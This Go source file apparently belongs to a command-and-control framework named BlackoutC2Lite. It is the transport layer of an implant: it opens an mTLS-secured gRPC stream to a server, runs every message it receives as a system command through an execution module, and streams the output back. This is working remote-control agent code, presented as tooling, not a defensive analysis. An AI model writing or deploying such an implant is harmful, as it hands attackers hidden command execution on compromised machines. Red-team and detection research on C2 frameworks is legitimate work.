package transports


import (
	"context"
	"io"
	pb "BlackoutC2Lite.linux/Core/Transports/example.com/project/pb"
	exec "BlackoutC2Lite.linux/Modules/Execution"
	"github.com/spiffe/go-spiffe/v2/spiffegrpc/grpccredentials"
	"github.com/spiffe/go-spiffe/v2/spiffeid"
	"github.com/spiffe/go-spiffe/v2/spiffetls/tlsconfig"
	"github.com/spiffe/go-spiffe/v2/workloadapi"
	"google.golang.org/grpc"

)

// Workload API socket path
const socketPath = "unix:///tmp/agent.sock"
const ıdserver = "spiffe://example.org/server"
const adress = "dns:///localhost:50051"

func main() {
	if err := run(context.Background()); err != nil {
		return
	}
}

func run(ctx context.Context) error {
	
	source, err := workloadapi.NewX509Source(ctx, workloadapi.WithClientOptions(workloadapi.WithAddr(socketPath)))
	if err != nil {
		return err
	}
	defer source.Close()

	// Allowed SPIFFE ID
	serverID := spiffeid.RequireFromString(ıdserver)

	conn, err := grpc.NewClient(adress, grpc.WithTransportCredentials(
		grpccredentials.MTLSClientCredentials(source, source, tlsconfig.AuthorizeID(serverID)),
	))

	if err != nil {
		return err
	}


	defer conn.Close()

	client := pb.NewMessengerClient(conn)

	stream, err := client.Communicate(ctx)
	if err != nil {
    	return err
	}

	for {
    	msg, err := stream.Recv()
    	if err == io.EOF {
        	return nil
    	}
    	if err != nil {
        	return err
    	}

	output, err := exec.CommandRun(msg.GetContent())
	if err != nil {
			return err 
	}
		
    err = stream.Send(&pb.Message{
        Content: output,
    })
    if err != nil {
        return err
    }
}
}